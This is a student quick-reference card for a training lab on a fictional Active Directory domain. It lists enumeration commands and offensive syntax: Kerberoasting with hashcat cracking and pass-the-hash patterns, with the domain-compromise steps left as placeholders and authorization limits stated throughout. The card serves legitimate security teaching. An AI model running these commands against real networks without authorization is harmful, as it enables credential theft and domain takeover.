---
id: LAB-03-QUICK
title: LAB-03 Quick Reference
type: lab-quick-reference
status: in-review
version: "0.9.0"
owner: course-owner
audience:
- student
export: include
last_reviewed: '2026-08-05'
tags: []
lab: LAB-03
modules:
- M06
- M07
- M08
- M09
- M10
- M11
---

# Play Ground — Quick Reference

> [!info] Scope
> Active Directory enumeration and validation syntax. Privileged credentials and exact vulnerable-object answers are intentionally omitted.

**Cadre guide:** Available to instructors in the master repository.

## Environment

| Hostname | Address | Role |
|---|---:|---|
| `hermanos-dc` | `10.10.10.10` | Domain Controller, DNS, AD CS, file server |
| `heisenberg` | `10.10.10.20` | Domain workstation |
| `capncook` | `10.10.10.30` | Domain workstation |

```text
Domain:     lospollos.local
NetBIOS:    LOSPOLLOS
DNS:        10.10.10.10
Gateway:    none
```

Optional `/etc/hosts` fallback:

```text
10.10.10.10 hermanos-dc hermanos-dc.lospollos.local lospollos.local
10.10.10.20 heisenberg heisenberg.lospollos.local
10.10.10.30 capncook capncook.lospollos.local
```

## 1. Initial Checks

```bash
ip -brief address
ip route
ping -c 2 10.10.10.10
nslookup lospollos.local 10.10.10.10
nslookup hermanos-dc.lospollos.local 10.10.10.10
```

Baseline scan:

```bash
sudo nmap -n -Pn -sS -sV -O \
  -p 53,88,135,139,389,445,464,593,636,3268,3269 \
  10.10.10.10 10.10.10.20 10.10.10.30 \
  -oA lospollos-baseline
```

Full scan:

```bash
sudo nmap -n -Pn -sS -p- --min-rate 1000 \
  <TARGET> -oA <TARGET>-full
```

## 2. Domain Identification

```bash
nxc smb 10.10.10.0/24
```

```bash
ldapsearch -x -H ldap://10.10.10.10 \
  -s base \
  namingContexts defaultNamingContext rootDomainNamingContext
```

## 3. SMB Enumeration

Anonymous:

```bash
smbclient -L //10.10.10.10/ -N
nxc smb 10.10.10.10 -u '' -p ''
```

Authenticated:

```bash
nxc smb 10.10.10.0/24 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Shares:

```bash
nxc smb 10.10.10.0/24 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --shares
```

Connect:

```bash
smbclient //10.10.10.10/<SHARE> \
  -U 'LOSPOLLOS/<USER>%<PASSWORD>'
```

Inside:

```text
ls
recurse ON
prompt OFF
mget *
exit
```

## 4. LDAP Enumeration

Users:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --users
```

Groups:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --groups
```

Password policy:

```bash
nxc smb 10.10.10.10 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --pass-pol
```

LDAP users with useful attributes:

```bash
ldapsearch -x \
  -H ldap://10.10.10.10 \
  -D '<USER>@lospollos.local' \
  -w '<PASSWORD>' \
  -b 'DC=lospollos,DC=local' \
  '(&(objectCategory=person)(objectClass=user))' \
  sAMAccountName description memberOf servicePrincipalName
```

Computers:

```bash
ldapsearch -x \
  -H ldap://10.10.10.10 \
  -D '<USER>@lospollos.local' \
  -w '<PASSWORD>' \
  -b 'DC=lospollos,DC=local' \
  '(objectClass=computer)' \
  dNSHostName operatingSystem
```

Review:

- `description`
- `memberOf`
- `servicePrincipalName`
- `userAccountControl`
- password-expiry indicators

## 5. RID and RPC Enumeration

```bash
nxc smb 10.10.10.10 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --rid-brute
```

```bash
rpcclient \
  -U 'LOSPOLLOS/<USER>%<PASSWORD>' \
  10.10.10.10
```

Useful commands:

```text
enumdomusers
enumdomgroups
queryuser <RID>
querygroupmem <RID>
getdompwinfo
quit
```

## 6. SPNs and Kerberoasting

List SPNs:

```bash
impacket-GetUserSPNs \
  lospollos.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.10.10.10
```

Request tickets:

```bash
impacket-GetUserSPNs \
  lospollos.local/<USER>:'<PASSWORD>' \
  -dc-ip 10.10.10.10 \
  -request \
  -outputfile kerberoast.hashes
```

Confirm hash type, then crack:

```bash
hashcat -m 13100 kerberoast.hashes <WORDLIST>
hashcat -m 13100 kerberoast.hashes <WORDLIST> --show
```

Record the account, SPN, encryption type, group membership, and credential scope.

## 7. Local Administrator Testing

```bash
nxc smb 10.10.10.20 10.10.10.30 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>'
```

```bash
nxc smb 10.10.10.20 10.10.10.30 \
  -d LOSPOLLOS \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --shares
```

Identity distinction:

```text
LOSPOLLOS\user = domain account
MACHINE\user   = local account
.\user         = local account on current host
```

## 8. Credential Manager and Mapped Drives

From an authorized Windows shell:

```cmd
whoami
net use
cmdkey /list
```

PowerShell:

```powershell
Get-PSDrive -PSProvider FileSystem
Get-SmbMapping
```

Record:

- drive letter;
- UNC target;
- alternate identity;
- saved credential target;
- current access.

Do not delete or overwrite stored credentials during enumeration.

## 9. AD CS Discovery

```bash
nmap -n -Pn -p 135,389,445,636 10.10.10.10
```

```bash
certipy find \
  -u '<USER>@lospollos.local' \
  -p '<PASSWORD>' \
  -dc-ip 10.10.10.10 \
  -enabled \
  -stdout
```

Record CA name, enabled templates, Web Enrollment exposure, and any template issues. AD CS installation alone does not prove an exploitable template.

## 10. BloodHound Collection

> [!warning] Module boundary
> For M07, students use the BloodHound CE-compatible collector path and stop at import confirmation plus one bounded relationship. Ticket requesting, cracking, path execution, and privilege use belong to later modules when explicitly authorized.


NetExec:

```bash
nxc ldap 10.10.10.10 \
  -d lospollos.local \
  -u '<USER>' \
  -p '<PASSWORD>' \
  --bloodhound \
  --collection All \
  --dns-server 10.10.10.10
```

BloodHound CE Python:

```bash
bloodhound-ce-python \
  -u '<USER>' \
  -p '<PASSWORD>' \
  -d lospollos.local \
  -ns 10.10.10.10 \
  -c All \
  --zip
```

Review:

- Domain Admin members;
- Kerberoastable users;
- local-administrator relationships;
- sessions;
- shortest paths;
- unusual ACLs.

## 11. Windows Host Enumeration

```cmd
whoami /all
hostname
systeminfo
ipconfig /all
route print
arp -a
net user
net localgroup Administrators
net share
net use
cmdkey /list
sc query
schtasks /query /fo LIST /v
```

PowerShell:

```powershell
Get-LocalUser
Get-LocalGroupMember Administrators
Get-CimInstance Win32_Service |
  Select-Object Name,StartName,State,PathName
```

## 12. Evidence

```bash
mkdir -p ~/labs/play-ground/{scans,ldap,bloodhound,loot,notes}
```

Use:

```bash
-oA ~/labs/play-ground/scans/<name>
```

Finding table:

| Finding | Host/object | Evidence | Impact | Follow-up |
|---|---|---|---|---|
|  |  |  |  |  |

## 13. M08 Post-Compromise Attack Reference

> [!danger] M08 boundary
> Use these syntax patterns only when the instructor explicitly authorizes the M08 activity. Do not expand placeholders into public-target examples or run outside LAB-03.

Create M08 artifact folders:

```bash
mkdir -p ~/labs/play-ground/m08/{pass-attacks,hashes,kerberoast,tokens,lnk,mimikatz,screenshots,notes}
```

Pass-the-password pattern:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  -d <DOMAIN> \
  -u '<USER>' \
  -p '<PASSWORD>'
```

Pass-the-hash pattern:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  -d <DOMAIN> \
  -u '<USER>' \
  -H '<NTLM_HASH>'
```

Local-authentication reminder:

```bash
nxc smb <TARGET_IP_OR_CIDR> \
  --local-auth \
  -u '<LOCAL_USER>' \
  -H '<NTLM_HASH>'
```

Hash-cracking scratch-file pattern:

```bash
echo '<NT HASH PART>' > ~/labs/play-ground/m08/hashes/ntlm.txt
```

Kerberoasting is covered in Section 6. For M08, record the account, SPN, ticket/hash artifact, cracking result or fallback result, privilege impact, and stop boundary before M09.

Token impersonation, LNK attack, and Mimikatz execution remain instructor-directed placeholder workflows in the module notes. For the token proof, record whether `ehrmantraut` was created or validated as a Backup Operators member for M09. Preserve that state for M09 if continuing, or clean it up/reset when directed. Do not paste broad credential-dumping output into general notes.

M08 evidence table:

| Technique | Input context | Target | Result | Evidence path | Interpretation | Stop boundary |
|---|---|---|---|---|---|---|
| Pass the password |  |  |  |  |  |  |
| Pass the hash |  |  |  |  |  |  |
| Kerberoasting |  |  |  |  |  |  |
| Token impersonation |  |  | `ehrmantraut` Backup Operators proof:  |  |  | Preserve for M09 or reset as directed |
| LNK file attack |  |  |  |  |  |  |
| Mimikatz |  |  |  |  |  |  |


## 14. M09 Domain Compromise Reference

> [!danger] M09 boundary
> Use these patterns only when the instructor explicitly authorizes the M09 activity. Do not expand placeholders into public-target examples or run outside LAB-03. Do not paste raw hashes, keys, tickets, or complete credential dumps into general notes.

Create M09 artifact folders:

```bash
mkdir -p ~/labs/play-ground/m09/{dcsync,ntds,backup-operators,tickets,validation,notes,screenshots}
```

Required M08 handoff state:

```text
`ehrmantraut` effective on `hermanos-dc` as Backup Operators and Remote Management Users
```

DCSync placeholder workflow:

```text
<PLACEHOLDER - impacket secretsdump with justdc and save to files>
```

Output listing placeholder:

```text
<PLACEHOLDER - list files created from previous command>
```

Backup Operators check:

```text
<PLACEHOLDER - CODE TO CHECK BACKUP OPERATORS OUTBOUND CONTROL>
```

Backup-mediated `NTDS.dit` workflow placeholders:

```text
<PLACEHOLDER - SCRIPT FOR DISKSHADOW>
<PLACEHOLDER - CODE FOR ROBOCOPY>
<PLACEHOLDER - CODE FOR ROBOCOPY CONTINUED>
<PLACEHOLDER - DOWNLOAD FILES>
```

Offline extraction placeholder:

```text
<PLACEHOLDER - impacket-secretsdump LOCAL>
```

Golden ticket placeholder workflow:

```text
<PLACEHOLDER - impacket lookupsid find domain sid>
<PLACEHOLDER - AES FOR KRBTGT>
<PLACEHOLDER - impacket-ticketer code>
<PLACEHOLDER - EXPORT CCACHE FILE>
<PLACEHOLDER - KLIST>
<PLACEHOLDER - impacket-psexec with ticket>
```

Time synchronization note:

```bash
sudo ntpdate -u hermanos-dc.lospollos.local
```

Silver ticket context:

```text
Service context: CIFS/SMB on hermanos-dc
SPN placeholder: <PLACEHOLDER - SPN>
```

Default controlled validation:

```text
Kerberos-authenticated SMB/CIFS validation against hermanos-dc using the approved identity/ticket context.
```

M09 evidence table:

| Technique | Source context | Target/artifact | Output reference | Interpretation | Stop boundary |
|---|---|---|---|---|---|
| DCSync |  |  |  |  |  |
| Backup-mediated `NTDS.dit` | `ehrmantraut` | `hermanos-dc` |  |  |  |
| Offline extraction |  |  |  |  |  |
| Golden ticket |  |  |  |  |  |
| Silver ticket demo/optional |  | `<PLACEHOLDER - SPN>` |  |  |  |
| Controlled validation |  | `hermanos-dc` SMB/CIFS |  |  | Stop after proof |

## 15. Common Mistakes

- Using NetBIOS where FQDN is required, or vice versa.
- Querying AD before DNS works.
- Confusing local and domain identities.
- Treating every SPN as automatically exploitable.
- Ignoring descriptions and mapped drives.
- Testing credentials only against the DC.
- Running BloodHound without the correct DNS server.
- Reporting relationships without evidence.
- Modifying the environment before documenting it.

## 16. Completion

- [ ] Domain and DNS identified.
- [ ] All hosts scanned.
- [ ] SMB shares enumerated.
- [ ] Users, groups, computers, and password policy enumerated.
- [ ] SPNs reviewed.
- [ ] Kerberoasting tested where authorized.
- [ ] Local-administrator relationships tested.
- [ ] Mapped drives and saved credentials reviewed.
- [ ] AD CS enumerated.
- [ ] BloodHound analyzed.
- [ ] Evidence organized.
- [ ] No unintended change left behind.

- [ ] M09 evidence and M10 handoff completed where authorized.
